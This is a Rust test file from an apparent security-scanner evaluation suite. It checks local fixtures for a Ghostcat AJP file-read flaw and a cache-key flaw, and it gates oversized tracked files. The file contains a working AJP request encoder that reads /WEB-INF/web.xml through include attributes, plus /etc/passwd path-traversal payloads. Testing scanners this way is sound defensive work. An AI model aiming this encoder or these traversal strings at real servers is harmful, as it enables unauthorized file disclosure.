        "{} pinned fixture row(s) broken:\n  {}",
        broken.len(),
        broken.join("\n  ")
    );
}

// ------------------------------------------------------------------ ghostcat fixture
//
// The guard for `tests/fixtures/ajp/server.py`, which is the only fixture in this repo whose
// subject is NOT an HTTP listener: the class under test (CVE-2020-1938) lives on a raw AJP/1.3
// forward connector, so the assertions that matter are made with `crate::agent::exec::ajp`'s
// own encoder — the bytes the agent will actually put on the wire — and with a plain HTTP
// request, which this port must answer with *nothing*. Booting both modes and pinning every
// row is what keeps `ghostcat.toml`/`ghostcat-clean.toml` from quietly measuring a fixture
// instead of a product: if the clean mode ever starts honouring an include, the goal-side
// suite stops proving anything, and this test fails first.
//
// One fixed connector port (8009, the connector's own default) and one mode at a time,
// deliberately: a `Fixture` holds its child, and two live fixtures cannot share the connector
// port. Run alongside the suites with `--test-threads=1`.

/// One AJP/1.3 round trip, with an encoder and a parser written *here*.
///
/// This is the "stdlib socket client" the guard is required to use, and using it is not
/// redundancy: it is a second independent implementation of the wire format, so a fixture and
/// a production encoder that agreed with each other and disagreed with the product could not
/// both pass this test and the golden-byte tests in `exec::ajp` (which are pinned to bytes
/// measured out of an unrelated reference client). `exec` is a private module, which is the
/// other reason the guard cannot reach for `send_forward`.
///
/// Returns `(status, body)`. A panic named in the message is a fixture defect, not a suite
/// failure to tolerate.
fn ajp_probe(port: u16, serve: &str, attrs: Vec<(String, String)>) -> (u16, Vec<u8>) {
    use std::io::{Read, Write};

    fn field(v: &str) -> Vec<u8> {
        let mut out = (v.len() as u16).to_be_bytes().to_vec();
        out.extend_from_slice(v.as_bytes());
        out.push(0);
        out
    }
    // The framed message body is `type + payload`; the payload starts at the verb byte.
    let mut body = vec![0x02u8]; // GET
    for f in [serve, serve, "127.0.0.1", "localhost", "localhost"] {
        body.extend(field(f));
    }
    body.extend(port.to_be_bytes());
    body.push(0x00); // is_ssl = false
    body.extend(1u16.to_be_bytes()); // one header
    body.extend(field("Host"));
    body.extend(field("localhost"));
    for (k, v) in &attrs {
        body.push(0x0A); // SC_A_REQ_ATTRIBUTE
        body.extend(field(k));
        body.extend(field(v));
    }
    body.push(0xFF); // exactly one terminator, and NONE before the attributes
    let mut msg = vec![0x02u8];
    msg.extend_from_slice(&body);
    let mut frame = b"\x12\x34".to_vec();
    frame.extend((msg.len() as u16).to_be_bytes());
    frame.extend(msg);

    let addr = std::net::SocketAddr::from((Ipv4Addr::LOCALHOST, port));
    let mut s = TcpStream::connect_timeout(&addr, Duration::from_secs(5))
        .unwrap_or_else(|e| panic!("connect 127.0.0.1:{port}: {e}"));
    s.set_read_timeout(Some(Duration::from_secs(10))).unwrap();
    s.write_all(&frame).unwrap();
    s.flush().unwrap();

    let mut need = |n: usize| -> Vec<u8> {
        let mut buf = vec![0u8; n];
        let mut got = 0usize;
        while got < n {
            match s.read(&mut buf[got..]) {
                Ok(0) => panic!("fixture closed the connection mid-message"),
                Ok(k) => got += k,
                Err(e) => panic!("read from the AJP port: {e}"),
            }
        }
        buf
    };
    let mut status = 0u16;
    let mut out: Vec<u8> = Vec::new();
    loop {
        let head = need(4);
        assert_eq!(&head[0..2], b"AB", "an AJP response begins with 0x41 0x42");
        let len = u16::from_be_bytes([head[2], head[3]]) as usize;
        let d = need(len);
        match d[0] {
            // One body message per frame, exactly as the container flushes them.
            0x03 => {
                let n = u16::from_be_bytes([d[1], d[2]]) as usize;
                out.extend_from_slice(&d[3..3 + n]);
            }
            0x04 => {
                status = u16::from_be_bytes([d[1], d[2]]);
                // Parse the header block properly rather than skipping it. `exec::ajp`'s
                // parser (the code the class ships) reads pairs until the 0xFF terminator and
                // rejects everything else, so a fixture that wrote a *count* word here — the
                // shape a forward *request* uses — would slip past a lenient reader and reach
                // the agent as "malformed", i.e. a dead connector. It did exactly that once.
                let mut q = 3usize;
                let mut found = 0usize;
                while q < d.len() && d[q] != 0xFF {
                    let hl = u16::from_be_bytes([d[q], d[q + 1]]) as usize;
                    q += 2 + hl + 1;
                    let vl = u16::from_be_bytes([d[q], d[q + 1]]) as usize;
                    q += 2 + vl + 1;
                    found += 1;
                    assert!(q <= d.len(), "header block runs past the message");
                }
                assert_eq!(
                    d.get(q),
                    Some(&0xFF),
                    "the response header block must end on a single 0xFF terminator"
                );
                assert_eq!(found, 1, "the fixture sends exactly one header");
                let text = String::from_utf8_lossy(&d[3..q]).into_owned();
                assert!(
                    text.contains("Content-Type"),
                    "the header block must name its content type: {text:?}"
                );
            }
            0x05 => return (status, out),
            other => panic!("unexpected AJP message type {other}"),
        }
    }
}

#[test]
fn ajp_fixture_leaks_only_the_include_and_only_in_defect_mode() {
    let script = crate_root().join("tests/fixtures/ajp/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-ajp-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let port = 8009u16;
    // The container's only 2xx route. The differential is served on it because an ordinary
    // forward is answered by the app's own filter chain, so the baseline leg needs a path the
    // container serves 2xx (see `attacks/ghostcat.rs::plan_probe`).
    let serve = "/";
    let xml = "ajp-xml";
    let ru = "javax.servlet.include.request_uri";
    let pi = "javax.servlet.include.path_info";
    let sp = "javax.servlet.include.servlet_path";
    let inc = |target: &str, served: &str| {
        vec![
            (sp.to_string(), String::new()),
            (pi.to_string(), target.to_string()),
            (ru.to_string(), served.to_string()),
        ]
    };

    // ---- defect: the shipped attribute pattern honours javax.servlet.include.*  ----
    let defect_log = dir.join("defect.log");
    let Some(fx) = start_fixture(
        &script,
        &defect_log,
        &[
            "--mode".into(),
            "defect".into(),
            "--ajp-port".into(),
            "8009".into(),
        ],
    ) else {
        return; // no usable python3: skipping is allowed, and only that
    };
    let base = fx.url();
    let read = |path: &str| -> (u16, usize) {
        let body = reqwest::blocking::Client::builder()
            .timeout(Duration::from_secs(5))
            .build()
            .unwrap()
            .get(format!("{base}{path}"))
            .send()
            .unwrap();
        let st = body.status().as_u16();
        (st, body.text().unwrap().len())
    };
    // The HTTP half of the differential, in the mode where the AJP half works.
    let (idx, _) = read("/");
    let (xml_http, xml_http_len) = read("/WEB-INF/web.xml");
    assert_eq!(idx, 200, "the served path is an ordinary 200 over HTTP");
    assert_eq!(
        xml_http, 404,
        "the protected path must stay refused over the HTTP listener ({xml_http_len}B read)"
    );
    // `/health` names the mode, so a suite failure can be read without the fixture's log.
    let health: serde_json::Value = reqwest::blocking::get(format!("{base}/health"))
        .unwrap()
        .json()
        .unwrap();
    assert_eq!(health["mode"], "defect");
    assert_eq!(health["protected_body"], "<web-app");

    // leg 1: attribute-free forward -> the home page, not a descriptor.
    let (baseline_status, baseline) = ajp_probe(port, serve, vec![]);
    assert_eq!(baseline_status, 200);
    let baseline_head = String::from_utf8_lossy(&baseline).into_owned();
    assert!(
        !baseline_head.trim_start().starts_with("<?xml"),
        "an attribute-free forward must not read as a descriptor"
    );
    // leg 2: the control. Including the page that is being served returns that page.
    let (control_status, control) = ajp_probe(port, serve, inc(serve, serve));
    assert_eq!(control_status, 200);
    assert_eq!(
        control, baseline,
        "the include SHAPE must not change the answer by itself"
    );
    // leg 3: the read. Same shape, different attribute value.
    let (primary_status, primary) = ajp_probe(port, serve, inc("/WEB-INF/web.xml", serve));
    assert_eq!(primary_status, 200);
    let text = String::from_utf8_lossy(&primary).into_owned();
    assert!(
        text.trim_start().starts_with("<?xml"),
        "{}",
        &text[..60.min(text.len())]
    );
    assert!(text.contains("<web-app"), "the descriptor's root element");
    assert_ne!(primary, baseline, "the differential is the finding");
    // Loud, so this guard can never pass by returning early: the three measured numbers are
    // the same triple `ghostcat.toml` documents.
    eprintln!(
        "ghostcat fixture (defect): baseline 200/{}B control {control_status}/{}B \
         primary {primary_status}/{}B; HTTP /WEB-INF/web.xml 404",
        baseline.len(),
        control.len(),
        primary.len()
    );
    // Nothing on this fixture identifies a product. The suites claim the class is decided by
    // the three legs, and the planner claims the transport is chosen from the operator's goal
    // text; both claims are only true if there is no banner to read instead, in either mode.
    let no_identity = |where_: &str, bytes: &[u8]| {
        let s = String::from_utf8_lossy(bytes).into_owned();
        for token in [
            "Apache", "apache", "Tomcat", "tomcat", "9.0.3", "Coyote", "Server:",
        ] {
            assert!(
                !s.contains(token),
                "{where_} carries the identity token {token:?}: {}",
                &s[..120.min(s.len())]
            );
        }
    };
    no_identity("defect baseline body", &baseline);
    no_identity("defect include body", &primary);
    assert!(
        primary.len() < baseline.len(),
        "the descriptor ({}B) is a different document than the home page ({}B)",
        primary.len(),
        baseline.len()
    );

    // fact 4: every traversal shape is refused, and carries no file bytes at all.
    for shape in [
        "/WEB-INF/../../etc/passwd",
        "/WEB-INF/..;/etc/passwd",
        "/WEB-INF/....//etc/passwd",
        "/WEB-INF/..%2f..%2fetc/passwd",
        "/WEB-INF/%2e%2e/%2e%2e/etc/passwd",
    ] {
        let (st, rb) = ajp_probe(port, serve, inc(shape, serve));
        let b = String::from_utf8_lossy(&rb).into_owned();
        assert_eq!(st, 500, "{shape} must be the normalization refusal");
        assert!(
            b.contains("normalized to [null]"),
            "{shape}: {}",
            &b[..80.min(b.len())]
        );
        assert!(!b.contains("root:"), "{shape} leaked passwd-shaped bytes");
        assert!(!b.contains("<web-app"), "{shape} leaked the descriptor");
        no_identity("defect traversal refusal", b.as_bytes());
    }
    // The protected path asked for *without* an include stays refused on this transport too:
    // the leak is the include, not the connector.
    let (no_attrs_status, _) = ajp_probe(port, "/WEB-INF/web.xml", vec![]);
    assert_eq!(no_attrs_status, 404, "no include attribute, no read");
    // An HTTP request to the connector port gets NO bytes: it is not an HTTP listener.
    assert!(
        http_on_raw_port(port).is_empty(),
        "the AJP port answered an HTTP request with valid HTTP"
    );
    drop(fx);

    // ---- clean: the patched default policy (measured 9.0.31, `unknownAttribute`) ----
    let clean_log = dir.join("clean.log");
    let Some(fx) = start_fixture(
        &script,
        &clean_log,
        &[
            "--mode".into(),
            "clean".into(),
            "--ajp-port".into(),
            "8009".into(),
        ],
    ) else {
        panic!("the clean mode must boot: the FP suite depends on it");
    };
    let base = fx.url();
    let (baseline2_status, _) = ajp_probe(port, serve, vec![]);
    assert_eq!(
        baseline2_status, 200,
        "the patched connector is still open and still serves ordinary forwards"
    );
    let (primary2_status, primary2) = ajp_probe(port, serve, inc("/WEB-INF/web.xml", serve));
    assert_eq!(
        primary2_status, 403,
        "the include attribute must be refused by policy in clean mode"
    );
    assert!(
        !String::from_utf8_lossy(&primary2)
            .into_owned()
            .contains("<web-app"),
        "clean mode leaked the descriptor"
    );
    // Any other attribute is refused too (the pattern is closed, not merely include-free).
    let (odd_status, _) = ajp_probe(port, serve, vec![("x-some-attr".into(), "1".into())]);
    assert_eq!(odd_status, 403);
    no_identity("clean refusal body", &primary2);
    eprintln!(
        "ghostcat fixture (clean): baseline {baseline2_status}/include {primary2_status}\
         /unknown-attr {odd_status}"
    );
    let (xml_http2, _) = {
        let r = reqwest::blocking::get(format!("{base}/WEB-INF/web.xml")).unwrap();
        (r.status().as_u16(), 0usize)
    };
    assert_eq!(xml_http2, 404, "the HTTP half never changes between modes");
    assert!(http_on_raw_port(port).is_empty());
    drop(fx);

    let _ = std::fs::remove_dir_all(&dir);
    let _ = xml;
}

/// Send a real HTTP/1.1 request to a raw port and return the bytes that came back (empty = the
/// connection was closed with no reply, which is the only acceptable answer from an AJP
/// connector).
fn http_on_raw_port(port: u16) -> Vec<u8> {
    use std::io::{Read, Write};
    let addr = std::net::SocketAddr::from((Ipv4Addr::LOCALHOST, port));
    let Ok(mut s) = TcpStream::connect_timeout(&addr, Duration::from_secs(3)) else {
        return Vec::new();
    };
    let _ = s.write_all(b"GET / HTTP/1.1\r\nHost: 127.0.0.1\r\nConnection: close\r\n\r\n");
    let _ = s.set_read_timeout(Some(Duration::from_secs(3)));
    let mut buf = Vec::new();
    let _ = s.read_to_end(&mut buf);
    buf
}

/// Ceiling for any single tracked file. The largest legitimate tracked file measured today is
/// `CHANGELOG.md` at ~300 KB; what this gate exists to stop is a build product entering the index.
/// The incident that prompted it: a lane left 191 MB of `readyhai` binaries in `./.localbin/`
/// inside its worktree during the 2026-12 campaign. They stayed untracked only because the agent
/// staged explicit paths — one `git add -A` away from a permanently bloated checkout.
const TRACKED_FILE_CEILING_BYTES: u64 = 1024 * 1024;

/// Append-only history files get a separate, higher allowance instead of exemption. Measured
/// growth (`git cat-file -s` at the first commit touching it each day): `CHANGELOG.md` went
/// 121,708 -> 310,753 bytes across 2026-12-22..30, ~21 KB/day sustained (~50 KB/day in the
/// heaviest stretch); under a shared 1 MiB ceiling every CI run would red roughly five weeks of
/// normal releasing later, and the panic text (written for binaries) would send whoever sees it
/// to delete history. 8 MiB is ~26x the largest text file today and still 24x under the 191 MB
/// incident -- append-only growth never plausibly reaches it. Allowance is by exact path, not by
/// extension or suffix, so every other markdown file (`HISTORY.md`, `CHANGELOG.md.bak`, any copy
/// under `docs/`) still walks the 1 MiB gate, and the ELF-magic arm outranks this allowance for
/// every path including the exempted one.
const APPEND_ONLY_ALLOWANCE_BYTES: u64 = 8 * 1024 * 1024;
const APPEND_ONLY_PATHS: &[&str] = &["CHANGELOG.md"];

/// Why a tracked path may not be committed, if it may not. Pure (path + bytes + size in, verdict
/// out) so the gate itself can be pinned by small fixtures instead of a 2 MB test file.
fn tracked_file_violation(rel: &str, head: &[u8], size: u64) -> Option<&'static str> {
    if head.starts_with(b"\x7fELF") {
        // The binary arm outranks every allowance: an ELF is a build product wherever it lives.
        return Some("is a compiled binary (ELF magic)");
    }
    let ceiling = if APPEND_ONLY_PATHS.contains(&rel) {
        APPEND_ONLY_ALLOWANCE_BYTES
    } else {
        TRACKED_FILE_CEILING_BYTES
    };
    if size > ceiling {
        return Some(if ceiling == APPEND_ONLY_ALLOWANCE_BYTES {
            "exceeds the 8 MiB append-only allowance"
        } else {
            "exceeds the 1 MiB tracked-file ceiling"
        });
    }
    None
}

#[test]
fn no_tracked_file_is_a_compiled_binary_or_oversized() {
    if Command::new("git").arg("--version").output().is_err() {
        eprintln!("skipping: no git");
        return;
    }
    // A `.git`-less source copy (release tarball, vendored copy) has no index to gate: skip,
    // the way the other git-dependent tests here skip, instead of failing on checkout shape.
    let inside = Command::new("git")
        .current_dir(crate_root())
        .args(["rev-parse", "--is-inside-work-tree"])
        .output();
    if !inside.map(|o| o.status.success()).unwrap_or(false) {
        eprintln!("skipping: not a git work tree");
        return;
    }
    let root = crate_root();
    let out = Command::new("git")
        .current_dir(&root)
        .args(["ls-files", "-z"])
        .output()
        .expect("`git ls-files` must run in a checkout");
    assert!(out.status.success(), "`git ls-files -z` failed");
    let mut checked = 0usize;
    for raw in out.stdout.split(|b| *b == 0) {
        if raw.is_empty() {
            continue;
        }
        // A non-UTF-8 filename is itself reportable with its bytes attached, not an unlabelled panic.
        let Ok(rel) = std::str::from_utf8(raw) else {
            panic!(
                "tracked path is not valid UTF-8: {:?}; rename it",
                String::from_utf8_lossy(raw)
            );
        };
        let p = root.join(rel);
        // A tracked-but-absent path is a dirty checkout, not a size or format violation.
        let Ok(md) = std::fs::metadata(&p) else {
            continue;
        };
        if !md.is_file() {
            continue;
        }
        let mut f = std::fs::File::open(&p)
            .unwrap_or_else(|e| panic!("cannot read tracked file `{rel}`: {e}"));
        // `read` may legally short-read; a partial header would wave an ELF past the magic arm.
        let mut head = [0u8; 8];
        let mut n = 0usize;
        while n < head.len() {
            match std::io::Read::read(&mut f, &mut head[n..]) {
                Ok(0) | Err(_) => break,
                Ok(got) => n += got,
            }
        }
        if let Some(why) = tracked_file_violation(rel, &head[..n], md.len()) {
            panic!(
                "tracked file `{rel}` {why}; build products and scratch must stay out of the \
                 index (scratch belongs outside the worktree; commit explicit paths, never \
                 `git add -A`)"
            );
        }
        checked += 1;
    }
    assert!(
        checked > 500,
        "sanity: expected the repo's ~1k tracked files, saw {checked}"
    );
}

#[test]
fn the_tracked_file_gate_flags_bins_and_bloat_but_not_ordinary_text() {
    // an ELF header at any size is a violation, even a 4-byte one
    assert_eq!(
        tracked_file_violation("a.rs", b"\x7fELF", 4),
        Some("is a compiled binary (ELF magic)")
    );
    // a fat ELF is caught by the magic first, on an exempt path too: the allowance is for text
    assert_eq!(
        tracked_file_violation(
            "CHANGELOG.md",
            b"\x7fELF\x02\x01\x01\x00",
            TRACKED_FILE_CEILING_BYTES * 40
        )
        .unwrap(),
        "is a compiled binary (ELF magic)"
    );
    // a plain text file one byte over the ceiling is the *size* violation
    assert_eq!(
        tracked_file_violation(
            "docs/big.md",
            b"# changelog",
            TRACKED_FILE_CEILING_BYTES + 1
        ),
        Some("exceeds the 1 MiB tracked-file ceiling")
    );
    // the changelog allowance: a 4 MiB CHANGELOG.md passes where 4 MiB under any other path
    // does not, and one byte past 8 MiB trips its own message
    assert_eq!(
        tracked_file_violation("CHANGELOG.md", b"# history", 4 * 1024 * 1024),
        None
    );
    assert_eq!(
        tracked_file_violation("docs/CHANGELOG.md", b"# history", 4 * 1024 * 1024).unwrap(),
        "exceeds the 1 MiB tracked-file ceiling"
    );
    assert_eq!(
        tracked_file_violation(
            "CHANGELOG.md",
            b"# history",
            APPEND_ONLY_ALLOWANCE_BYTES + 1
        )
        .unwrap(),
        "exceeds the 8 MiB append-only allowance"
    );
    // at the ceiling exactly it still fits, and ordinary files never trip
    assert_eq!(
        tracked_file_violation("src/main.rs", b"fn main() {}", 10),
        None
    );
    assert_eq!(
        tracked_file_violation("install.sh", b"#!/bin/sh\n", TRACKED_FILE_CEILING_BYTES),
        None
    );
}
/// The `cache-key` pair measures what a *cache* does with two URLs, so the fixture's own
/// behaviour -- not any Rust code -- is the thing this pins. Prose in `EXPECTED.md` is not a
/// gate: a fixture edit (a clean mode that shares entries, a page that stops varying with its
/// URL, the storability trap losing its `no-store`, hit headers appearing on the JSON API) would
/// leave both eval suites printing their expected verdicts while they measured nothing at all.
/// So boot both modes and pin, per leg:
///
/// * **defect**: a fresh buster misses, the *second* fresh buster for the same path is answered
///   `x-cache: HIT` with the **first** buster's bytes, and the bare path is served the same
///   entry too (`A == B == C`, whole-query exclusion, the shape whose control agrees);
/// * **clean**: each fresh buster is its own cold object (`MISS`) with bytes that **differ**, and
///   the *exact* repeat still hits with byte-identical bytes -- so silence on the clean side
///   means "the query is in the key", never "the cache is gone";
/// * both modes, both cases: the pages' `Cache-Control` permits shared storage, because if it
///   did not, `oracle::cache::shared_storage_permitted` would (correctly) refuse the finding and
///   this fixture would be measuring its own gate instead of the key;
/// * **both modes**: `/metrics` wears `x-cache: HIT` + a week of `Age` + `no-store` (the
///   contradictory shape the storability gate exists for -- asserted *through the real judge*
///   below, not just as headers), and `/api/reports/*` carries no cache-status header at all.
///
/// The judge is then run over the legs the fixture actually produced, which closes the loop a
/// stage test cannot: stage tests feed the oracle a synthesised edge, this asserts what the edge
/// serves through `key_scope_verdict`.
#[test]
fn cache_key_fixture_shares_entries_only_when_the_key_omits_the_query() {
    use crate::agent::{
        CacheHit, KeyScope, KeyScopeProbe, interpret_headers, key_scope_verdict,
        shared_storage_permitted,
    };

    let script = crate_root().join("tests/fixtures/cache-key/server.py");
    let dir = std::env::temp_dir().join(format!("rh-eval-ckey-{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    let c = reqwest::blocking::Client::builder()
        // No redirect following: the differential reads the raw answer of each leg, and a client
        // that silently followed one could warm an entry this table does not account for.
        .redirect(reqwest::redirect::Policy::none())
        .timeout(Duration::from_secs(5))
        .build()
        .unwrap();

    // One leg: status, the x-cache reading the judge would make, storability, and the body.
    type Leg = (u16, CacheHit, bool, String);

    // Boot per mode and return everything the assertions need, so no shared mutable base URL is
    // involved: each mode gets its own process on its own port, torn down before the next boots.
    struct Run {
        pages: Vec<Leg>,
        metrics: Leg,
        api: Leg,
        index: Vec<Leg>,
        exact_repeat: Vec<Leg>,
    }
    let boot = |clean: bool| -> Run {
        let args: Vec<String> = if clean {
            vec!["--clean".to_string()]
        } else {
            vec![]
        };
        let log = dir.join(format!(
            "req-{}.log",
            if clean { "clean" } else { "defect" }
        ));
        let Some(fx) = start_fixture(&script, &log, &args) else {
            panic!("the cache-key fixture must boot for this test to mean anything");
        };
        let base = fx.url();
        let get = |url: String| -> Leg {
            let resp = c
                .get(url)
                .send()
                .expect("a served page must answer; a hung fixture is a broken fixture");
            let st = resp.status().as_u16();
            let mut headers: Vec<(String, String)> = Vec::new();
            for (name, value) in resp.headers().iter() {
                let v = value.to_str().unwrap_or_default().to_string();
                if name.as_str().eq_ignore_ascii_case("server") {
                    let lower = v.to_ascii_lowercase();
                    assert!(
                        !lower.contains("python") && !lower.contains("basehttp"),
                        "the fixture discloses its interpreter in `Server: {v:?}` — a \
                         version-banner finding would compete with the one class this fixture \
                         exists to grade"
                    );
                }
                headers.push((name.as_str().to_string(), v));
            }
            // Exactly the reductions production makes: the hit vocabulary and the storability
            // gate, over the header block as it actually arrived.
            let hit = interpret_headers(headers.iter().map(|(n, v)| (n.as_str(), v.as_str())));
            let storable =
                shared_storage_permitted(headers.iter().map(|(n, v)| (n.as_str(), v.as_str())));
            (st, hit, storable, resp.text().unwrap_or_default())
        };
        let three = |path: &str| -> Vec<Leg> {
            // Warm-up first, the way a crawler does: the index entry predates the differential.
            let _ = get(format!("{base}{path}"));
            vec![
                get(format!("{base}{path}?q=rha0f11e21")),
                get(format!("{base}{path}?q=rhb7c0de52")),
                get(format!("{base}{path}")),
            ]
        };
        let r = Run {
            pages: three("/docs/1/page"),
            index: three("/"),
            // The exact repeat the clean mode MUST still serve from its own entry.
            exact_repeat: {
                let first = get(format!("{base}/docs/2/page?q=rhc1e2d3f4"));
                let again = get(format!("{base}/docs/2/page?q=rhc1e2d3f4"));
                vec![first, again]
            },
            metrics: get(format!("{base}/metrics")),
            api: get(format!("{base}/api/reports/latest")),
        };
        drop(fx);
        r
    };

    let defect = boot(false);
    let clean = boot(true);

    let x = |l: &Leg| l.1;
    let body = |l: &Leg| l.0;

    // ---------------------------------------------------------------- defect mode
    for (label, legs3) in [
        ("GET /docs/1/page", &defect.pages),
        ("GET /", &defect.index),
    ] {
        assert_eq!(
            body(&legs3[0]),
            200,
            "{label}: leg A must be served, got {}",
            body(&legs3[0])
        );
        assert!(
            legs3[0].2,
            "{label}: the page's Cache-Control refuses shared storage, so the storability gate \
             would (correctly) block the finding and this fixture would measure its own gate"
        );
        assert!(
            x(&legs3[1]).is_hit(),
            "{label}: leg B must be answered from an entry, x-cache read {:?}",
            x(&legs3[1])
        );
        assert_eq!(
            legs3[1].3, legs3[0].3,
            "{label}: the entry answered leg B with different bytes, so no key claim is \
             available and the defect mode has stopped modelling the defect"
        );
        // A == B == C: the bare path lands on the same entry, the whole-query-exclusion shape.
        assert_eq!(
            legs3[2].3, legs3[0].3,
            "{label}: the unparameterised control did not land on the same entry"
        );
        // And the judge, over exactly these legs, says the class.
        let p = KeyScopeProbe {
            buster_a_body: legs3[0].3.clone(),
            buster_a_hit: x(&legs3[0]),
            buster_a_status: legs3[0].0,
            buster_b_body: legs3[1].3.clone(),
            buster_b_hit: x(&legs3[1]),
            buster_b_status: legs3[1].0,
            unparameterised_body: legs3[2].3.clone(),
            unparameterised_hit: x(&legs3[2]),
            unparameterised_status: legs3[2].0,
            legs_truncated: false,
            b_shared_storable: legs3[1].2,
            transport: None,
        };
        match key_scope_verdict(&p) {
            KeyScope::IgnoresQuery { control_agrees, .. } => assert!(
                control_agrees,
                "{label}: the fixture's bare path answered differently; the narrowed-claim path \
                 is no longer what this suite exercises"
            ),
            other => panic!("{label}: defect mode must yield the key claim, got {other:?}"),
        }
    }

    // ---------------------------------------------------------------- clean mode
    for (label, legs3) in [("GET /docs/1/page", &clean.pages), ("GET /", &clean.index)] {
        assert!(
            !x(&legs3[1]).is_hit(),
            "{label}: clean mode answered a FRESH buster from an entry -- the key would include \
             nothing, and the clean suite would be measuring the defect"
        );
        assert_ne!(
            legs3[1].3, legs3[0].3,
            "{label}: a fresh query string returned identical bytes in clean mode, so the \
             differential could not see the query reach the origin"
        );
        assert!(
            legs3[0].2 && legs3[1].2,
            "{label}: clean-mode pages must still be sharably cacheable, or this side stops \
             being a live cache"
        );
        let p = KeyScopeProbe {
            buster_a_body: legs3[0].3.clone(),
            buster_a_hit: x(&legs3[0]),
            buster_a_status: legs3[0].0,
            buster_b_body: legs3[1].3.clone(),
            buster_b_hit: x(&legs3[1]),
            buster_b_status: legs3[1].0,
            unparameterised_body: legs3[2].3.clone(),
            unparameterised_hit: x(&legs3[2]),
            unparameterised_status: legs3[2].0,
            legs_truncated: false,
            b_shared_storable: legs3[1].2,
            transport: None,
        };
        assert_eq!(
            key_scope_verdict(&p),
            KeyScope::QueryKeyed,
            "{label}: the query-keyed edge must read as the named negative"
        );
    }
    // The exact repeat still hits, in clean mode: the cache is alive, only its key is correct.
    let (first, again) = (&clean.exact_repeat[0], &clean.exact_repeat[1]);
    assert!(
        x(again).is_hit(),
        "clean mode stopped serving an exact-repeat request from its own entry, so the clean \
         suite would be measuring an absent cache rather than a correctly-keyed one"
    );
    assert_eq!(
        first.3, again.3,
        "clean mode served an exact repeat different bytes: the stored object is not the object"
    );
    // And in defect mode too (its key is narrower, not absent).
    assert!(
        x(&defect.exact_repeat[1]).is_hit(),
        "defect mode stopped serving an exact repeat from an entry"
    );

    // ---------------------------------------------------------------- the trap, both modes
    for (mode, run) in [("defect", &defect), ("clean", &clean)] {
        let (st, hit, storable, mbody) = (
            &run.metrics.0,
            &run.metrics.1,
            run.metrics.2,
            &run.metrics.3,
        );
        assert_eq!(*st, 200, "{mode}: /metrics must answer");
        assert!(
            hit.is_hit(),
            "{mode}: /metrics lost the hit furniture, so the storability gate this fixture \
             exists to exercise is no longer being exercised ({hit:?})"
        );
        assert!(
            !storable,
            "{mode}: /metrics no longer refuses shared storage -- the contradictory shape is \
             gone and a naive emitter would now be *right* to report it"
        );
        // Through the real judge: identical-buster legs on THIS response must not conclude.
        let p = KeyScopeProbe {
            buster_a_body: mbody.clone(),
            buster_a_hit: *hit,
            buster_a_status: *st,
            buster_b_body: mbody.clone(),
            buster_b_hit: *hit,
            buster_b_status: *st,
            unparameterised_body: mbody.clone(),
            unparameterised_hit: *hit,
            unparameterised_status: *st,
            legs_truncated: false,
            b_shared_storable: storable,
            transport: None,
        };
        match key_scope_verdict(&p) {
            KeyScope::Unevaluable(why) => assert!(
                why.contains("shared cache must not hold") || why.contains("trivially short"),
                "{mode}: /metrics refused for the wrong reason: {why}"
            ),
            other => panic!("{mode}: the storability trap produced {other:?} -- the gate is gone"),
        }
        // /api/* has no cache-status header at all: never a source of the finding either way.
        assert!(
            matches!(run.api.1, CacheHit::Silent | CacheHit::Present),
            "{mode}: /api/reports/latest carried a cache-hit reading: {:?}",
            run.api.1
        );
        assert!(!run.api.2, "{mode}: /api must stay no-store");
    }

    // Drift check against the suite files: the components this fixture serves are what the
    // expectations name, or a suite silently stops asserting the route it was written for.
    let defect_toml =
        std::fs::read_to_string(crate_root().join("tests/eval/cache-key.toml")).unwrap();
    let clean_toml =
        std::fs::read_to_string(crate_root().join("tests/eval/cache-key-clean.toml")).unwrap();
    let target = |t: &str| {
        t.lines()
            .find(|l| l.trim().starts_with("server ="))
            .and_then(|l| l.split('"').nth(1))
            .unwrap_or_default()
            .to_string()
    };
    assert!(
        target(&defect_toml).ends_with("tests/fixtures/cache-key/server.py"),
        "cache-key suite points elsewhere: {}",
        target(&defect_toml)
    );
    assert_eq!(
        target(&defect_toml),
        target(&clean_toml),
        "the twins must run one fixture, seen from both sides"
    );
    assert!(
        clean_toml.contains(r#"server_args = ["--clean"]"#),
        "cache-key-clean lost its --clean flag and now measures the defect"
    );
    assert!(
        defect_toml.contains(r#"rule = "cache_key_ignores_query""#),
        "cache-key suite asserts a rule other than the class"
    );
    assert!(
        clean_toml.contains("max_false_positives = 0") && clean_toml.contains("forbid_verdict"),
        "the clean side stopped being graded on silence"
    );
    for name in ["\"/\"", "\"/docs/1/page\""] {
        assert!(
            defect_toml.contains(&format!("component = {name}")),
            "cache-key.toml no longer expects a finding on {name}; the planner's route order \
             changed and the second probe is silently unasserted"
        );
    }

    let _ = std::fs::remove_dir_all(&dir);
}
